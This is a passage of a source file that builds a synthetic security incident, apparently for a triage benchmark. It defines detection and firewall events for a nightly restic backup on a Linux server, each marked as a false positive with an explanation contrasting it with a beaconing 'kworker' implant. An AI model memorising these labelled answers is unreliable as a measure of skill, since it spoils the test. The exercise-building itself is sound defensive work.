      expected_verdict: "fp",
      description:
        `cron on nix-bkp-01 started /usr/bin/restic as user backup: backup of /srv/data to repository s3:https://${backupRepo.domain}/${backupRepo.bucket}.`,
      fp_explanation:
        "This is the server's intended nightly workload, provisioned by an administrator. Compare it attribute by attribute with kworker: it runs from /usr/bin (not a dot-directory under a home), it runs as the dedicated backup account rather than svc-backup, its cron entry is the root-owned /etc/cron.d/northwind-backup (no per-user crontab was touched), and its command line names the destination it is about to talk to, the company's Backblaze B2 bucket. The firewall session that follows is one long bulk upload to that storage endpoint, not a few kilobytes every five minutes to a bare IP. 'Outbound TLS from a backup server at night' is not a verdict either way; the process, account and destination are.",
      process: {
        name: "restic",
        pid: 2103,
        path: "/usr/bin/restic",
        parent_name: "cron",
        parent_pid: 2101,
        cmdline: `/usr/bin/restic -r s3:https://${backupRepo.domain}/${backupRepo.bucket} backup /srv/data --exclude-caches --quiet`,
        user: "backup",
        hash: { sha256: makeSha256("restic_0_16_4_linux_amd64") },
      },
      raw: {
        "crowdstrike.event_simpleName": "ProcessRollup2",
        "crowdstrike.FileName": "restic",
        "crowdstrike.FilePath": "/usr/bin/",
        "crowdstrike.ImageFileName": "/usr/bin/restic",
        "crowdstrike.CommandLine": `/usr/bin/restic -r s3:https://${backupRepo.domain}/${backupRepo.bucket} backup /srv/data --exclude-caches --quiet`,
        "crowdstrike.RawProcessId": "2103",
        "crowdstrike.ParentBaseFileName": "cron",
        "crowdstrike.UserName": "backup",
        "crowdstrike.UID": "34",
        "crowdstrike.GID": "34",
        "crowdstrike.SHA256HashData": makeSha256("restic_0_16_4_linux_amd64"),
        "crowdstrike.event_platform": "Lin",
        "crowdstrike.ComputerName": host.name,
      },
    },

    csNetwork({
      id: "lsp_16a_restic_connect", ts: T(95 * MIN + 20 * SEC), host: host.name, user: "backup", srcIp: host.privateIp,
      remoteIp: backupRepo.ip, remotePort: 443, localPort: 40112, application: "tls",
      processName: "restic", processPath: "/usr/bin/restic", pid: 2103, parentName: "cron", parentPid: 2101,
      cmdline: `/usr/bin/restic -r s3:https://${backupRepo.domain}/${backupRepo.bucket} backup /srv/data --exclude-caches --quiet`,
      sha256: makeSha256("restic_0_16_4_linux_amd64"), severity: "medium",
      description: "restic (pid 2103) on nix-bkp-01 connected to 149.137.140.21 on port 443 from local port 40112.",
    }),

    // ── 17. BENIGN DISCRIMINATOR, the backup's own outbound session ───────────
    {
      id: "lsp_17_backup_upload",
      ts: T(118 * MIN),
      source: "firewall",
      vendor: "FortiGate",
      event_type: "net_connection",
      hostname: host.name,
      src_ip: host.privateIp,
      src_port: 40112,
      dst_ip: backupRepo.ip,
      dst_port: 443,
      protocol: "tcp",
      severity: "informational",
      expected_verdict: "fp",
      description:
        "Firewall closed a 1,380-second session from nix-bkp-01 (10.40.2.15:40112) to 149.137.140.21:443 under the Allow-Outbound-Internet rule, 1,874,329,612 bytes sent, 6,912,448 received.",
      fp_explanation:
        "This is restic's upload, not a second channel. It opened as the backup job started, it went to the object-storage endpoint named in restic's own command line (149.137.140.21 is Backblaze B2's EU-central S3 endpoint), and it is a single long bulk transfer. The kworker sessions are the opposite shape: about 1.9 KB out every five minutes, three seconds each, to a hosting-provider address no process on this server is configured to use. Both left through the same catch-all Allow-Outbound-Internet rule, which is why the rule proves nothing on its own.",
      network: { domain: backupRepo.domain, bytes_out: 1_874_329_612, bytes_in: 6_912_448 },
      raw: {
        "data.type": "traffic",
        "data.subtype": "forward",
        "data.logid": "0000000013",
        "data.level": "notice",
        "data.action": "close",
        "data.srcip": host.privateIp,
        "data.srcport": "40112",
        "data.srcintf": "port3",
        "data.dstip": backupRepo.ip,
        "data.dstport": "443",
        "data.dstintf": "wan1",
        "data.proto": "6",
        "data.policyid": "42",
        "data.policyname": "Allow-Outbound-Internet",
        "data.service": "HTTPS",
        "data.dstcountry": "Netherlands",
        "data.sentbyte": 1_874_329_612,
        "data.rcvdbyte": 6_912_448,
        "data.duration": 1_380,
        "data.vd": "root",
      },
    },
  ];

  // Every event belongs to the one incident.
  for (const e of events) e.incident_id = INCIDENT;

  return {
    title: "Falcon detection on a Linux backup server",
    events, T, MIN, SEC, host, attacker, backupRepo, implantHash, implantPath, payloadUrl, cronLine,
  };
}
